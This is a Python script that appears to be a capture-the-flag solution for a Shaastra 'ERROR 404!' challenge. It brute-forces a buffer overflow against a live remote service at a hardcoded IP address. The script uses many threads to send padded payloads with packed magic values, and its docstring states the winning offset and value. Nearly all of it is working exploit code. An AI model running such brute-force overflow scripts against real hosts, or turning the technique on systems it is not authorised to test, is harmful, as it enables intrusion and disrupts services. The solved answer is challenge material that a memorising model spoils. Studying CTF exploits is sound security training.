"""
ERROR 404! (Shaastra) — black-box discovery script

I could not download the attached `err` binary, so I treated the
live service as an oracle. Every failed login returns exactly:

    Error 404 !\n

Anything else is interesting. This script brute-forces:

  * offset      — 0..1100 bytes of 'A' padding, and
  * access level — a list of plausible magic values (little-endian)

and prints every response that is not the standard failure.

Winning combination: offset 76, value 1337.

    python bruteforce.py
"""

import concurrent.futures
import socket
import struct

HOST = "34.100.195.217"
PORT = 5001
FAILURE = b"Error 404 !\n"

VALUES = [404, 1028, 1337, 31337, 1, 42, 10, 9999, -1, 0xDEADBEEF, 4040]
MAX_OFFSET = 1100
WORKERS = 40


def trial(payload: bytes) -> bytes:
    try:
        with socket.create_connection((HOST, PORT), timeout=5) as s:
            s.settimeout(2)
            s.recv(4096)  # "Enter your username: "
            s.sendall(payload + b"\n")
            out = b""
            try:
                while True:
                    chunk = s.recv(4096)
                    if not chunk:
                        break
                    out += chunk
            except socket.timeout:
                pass
            return out
    except Exception:
        return b""


def attempt(job):
    value, offset = job
    payload = b"A" * offset + struct.pack("<I", value & 0xFFFFFFFF)
    out = trial(payload)
    if out not in (FAILURE, b""):
        print(f"HIT  value={value}  offset={offset}  ->  {out!r}", flush=True)
        return value, offset, out
    return None


def main() -> None:
    jobs = [(v, off) for v in VALUES for off in range(MAX_OFFSET + 1)]
    print(f"Trying {len(jobs)} offset x value combinations...")

    hits = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=WORKERS) as ex:
        for i, result in enumerate(ex.map(attempt, jobs)):
            if result:
                hits.append(result)
            if i % 2000 == 0:
                print(f"...{i}/{len(jobs)}", flush=True)

    print("\nHits:", hits)


if __name__ == "__main__":
    main()
